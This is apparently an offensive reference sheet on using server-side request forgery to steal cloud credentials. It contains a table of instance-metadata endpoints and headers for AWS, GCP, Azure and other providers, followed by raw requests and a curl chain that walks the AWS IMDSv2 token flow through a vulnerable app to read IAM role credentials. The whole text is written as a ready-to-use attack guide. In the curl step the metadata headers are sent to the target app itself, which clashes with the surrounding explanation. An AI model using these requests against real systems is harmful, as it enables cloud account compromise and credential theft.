# Cloud metadata endpoints

Once you have any SSRF primitive, identify the hosting provider first, then hit the matching
endpoint below.

| Cloud | Endpoint | Required headers | Notes |
|---|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | none | direct GET, easiest to exploit |
| AWS IMDSv2 | `http://169.254.169.254/latest/api/token` (PUT), then use the token | `X-aws-ec2-metadata-token: <token>` | blocks plain SSRF; also reduces the hop limit |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | header is mandatory; `http://metadata` also works as a shorthand |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | header mandatory, except `/metadata/v1/instanceinfo` which works without it |
| Azure WireServer | `http://168.63.129.16/machine/` | — | internal VM config endpoint |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | — | no header needed |
| DigitalOcean (alt) | `http://169.254.169.254/metadata/v1.json` | — | JSON form |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | — | |
| AWS ECS | `http://169.254.170.2/v2/credentials/<GUID>` | — | needs the GUID from an env var |
| Oracle Cloud | `http://169.254.169.254/opc/v1/instance/` | — | |
| Equinix Metal | `http://169.254.169.254/metadata` | — | legacy `metadata.packet.net/userdata` now redirects here |
| OpenStack | `http://169.254.169.254/openstack/latest/meta_data.json` | — | |

## AWS IMDSv2 token-flow bypass

Many filters block the well-known metadata IP but don't account for the two-step IMDSv2 flow —
if the SSRF sink can be made to issue a PUT and set a custom header, the "protection" doesn't
apply:

```
# Step 1 — get a token (needs PUT + a custom header)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2 — use it
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
X-aws-ec2-metadata-token: <TOKEN_FROM_STEP_1>
```

Realistic ways an app's SSRF sink ends up supporting this flow:
- It accepts a `method` parameter alongside `url`, e.g. `{"url": "...", "method": "PUT", "headers": {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}}`
- It honors `X-HTTP-Method-Override: PUT` on a request that's otherwise a GET-only proxy
- It's a webhook/API-gateway feature that always supported arbitrary methods and headers

Example curl chain once you've confirmed the sink supports it:
```bash
curl -s -X PUT "https://target.com/api?url=http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"

curl -s "https://target.com/api?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME" \
  -H "X-aws-ec2-metadata-token: TOKEN"
```
